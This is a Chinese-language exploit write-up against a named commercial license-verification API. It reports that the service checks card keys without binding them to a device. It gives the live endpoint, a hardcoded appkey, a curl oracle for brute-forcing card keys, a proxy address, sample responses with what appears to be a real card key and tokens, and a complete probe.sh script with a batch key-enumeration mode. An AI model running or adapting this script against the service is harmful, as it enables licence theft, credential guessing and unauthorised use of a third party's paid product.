# T3 网络验证 卡密无鉴权 Oracle / 任意 imei 抢登录 / 无鉴权解绑（官方 Java SDK 协议复刻）

## 结论
- `POST https://api.t3yanzheng.com/F2FA89AD46C050B2` 只验证卡密，**完全忽略 imei**。
- 任意 imei 登录成功即 code=200，返回该卡 id / end_time / amount / token / statecode。
- 同一卡可多设备并存，抢登不踢原设备（无互斥），可无限借用 + 心跳续期。
- 协议、appkey、RSA 公钥全部来自公开 SDK，可离线伪造，无需客户端。

## 前置
1. pub.pem = SDK 中的 RSA 公钥（`openssl rsa -pubin -in pub.pem -text` 可确认）。
2. appkey = `5d116108006a454d538839ccff2d32f9`（SDK 硬编码）。
3. 一把真实卡密；无卡可先用明文 oracle 撞库：
   `curl -sk 'https://api.t3yanzheng.com/login?kami=XXXX&imei=1'` → 201 不存在，200 存在。
4. 出口需为 CN 代理（示例 `-x http://120.232.115.57:17981`），直连 origin 常返回 000。

## 协议
- `kami` / `imei` / `t=` 各自先用公钥 RSA/ECB/PKCS1 加密再 hex。
- 明文拼串 `kami=<enc>&imei=<enc>&t=<enc>` 后 append appkey 取 md5，再用同一公钥签名该 md5 → `s`。
- body = 加密字段串 + `&s=<encSign>`，POST。响应为 base64(128 字节分块密文)，用 `openssl pkeyutl -verifyrecover -pubin -inkey pub.pem` 每 128 字节分块解出明文 JSON。

## 复现
```bash
./probe.sh login Y43495D9E0CEEBAAD095B91999129E96 ORIG-DEVICE-01
# {"code":200,"id":"13411953","end_time":"2027-03-12 01:21:24","amount":"1年","token":"75a2…","statecode":"ce30…","imei":"ORIG-DEVICE-01"}

./probe.sh login Y43495D9E0CEEBAAD095B91999129E96 ATTACKER-PC-09
# 仍 200，同一 id/到期，token/statecode 换成 40cd…/2f12… —— 无 imei 强绑定

./probe.sh hb Y43495D9E0CEEBAAD095B91999129E96 <受害者旧statecode>   # 200 心跳验证成功（没被踢）
./probe.sh hb Y43495D9E0CEEBAAD095B91999129E96 <攻击者statecode>     # 200，攻击者可自行续期
```

阴性对照：卡号截 1 位 / 改 1 位均 `{"code":201,"msg":"卡密不存在"}`（33 位 = Y+32hex，无校验位，只能精确匹配或撞库）。

## 解绑（未闭环）
`POST https://www.t3yanzheng.com/unbound.php?act=unbound&code=09FDA1BECFF0A578`，body `kami=…&ipun=0&ticket=&randstr=`；返回 `{"code":-1,"msg":"程序不存在"}` 说明 code 是“程序公开码”而非登录码，需登录后台取 / 取 SDK 下发值。

## probe.sh
```bash
#!/usr/bin/env bash
# usage: ./probe.sh login <card> [imei] | hb <card> <statecode> | batch <file> [imei] | unbind <card> [imei]
KEY=5d116108006a454d538839ccff2d32f9
HOST=${HOST:-w.t3yanzheng.com}
PROXY=${PROXY:-http://120.232.115.57:17981}
LOGINCODE=${LOGINCODE:-F2FA89AD46C050B2}; UNBINDCODE=${UNBINDCODE:-F2FA89AD46C050B2}; HBCODE=${HBCODE:-B1D2263C3702177F}
cd "$(dirname "$0")"
enc(){ printf %s "$1" | openssl pkeyutl -encrypt -pubin -inkey pub.pem -pkeyopt rsa_padding_mode:pkcs1 | xxd -p -c999 | tr a-f A-F; }
dec(){ local f; f=$(mktemp); cat > "$f"; local sz; sz=$(stat -c%s "$f"); local o=0
  while [ $o -lt $sz ]; do tail -c +$((o+1)) "$f" | head -c 128 | openssl pkeyutl -verifyrecover -pubin -inkey pub.pem 2>/dev/null; o=$((o+128)); done; }
req(){ local code=$1; shift; local s="" body="" pair
  for pair in "$@"; do local k=${pair%%=*} v=${pair#*=}; local ev; ev=$(enc "$v"); s+="$k=$ev&"; body+="$k=$ev&"; done
  s+="$KEY"
  local sv; sv=$(enc "$(printf %s "$s" | md5sum | cut -d' ' -f1)")
  body+="s=$sv"
  curl -s --max-time 30 --retry 5 --retry-all-errors --retry-delay 1 -x "$PROXY" \
       -H 'Content-Type: application/x-www-form-urlencoded' --data "$body" "https://$HOST/$code" | base64 -d 2>/dev/null | dec
}
cmd=$1; card=$2; imei=${3:-PROBE$RANDOM}
case $cmd in
 login) echo "{\"input\":\"$card\",\"resp\":$(req "$LOGINCODE" "kami=$card" "imei=$imei" "t=$(date +%s)")}";;
 hb) echo "{\"resp\":$(req "$HBCODE" "kami=$card" "statecode=$3" "t=$(date +%s)")}";;
 batch) while read -r k; do [ -z "$k" ] && continue; r=$(req "$LOGINCODE" "kami=$k" "imei=${3:-BATCH221}" "t=$(date +%s)"); echo "$k -> $(echo "$r" | head -c 90)"; sleep 0.3; done < "$2";;
 unbind) echo "{\"input\":\"$card\",\"resp\":$(req "$UNBINDCODE" "kami=$card" "imei=$imei" "t=$(date +%s)")}";;
esac
```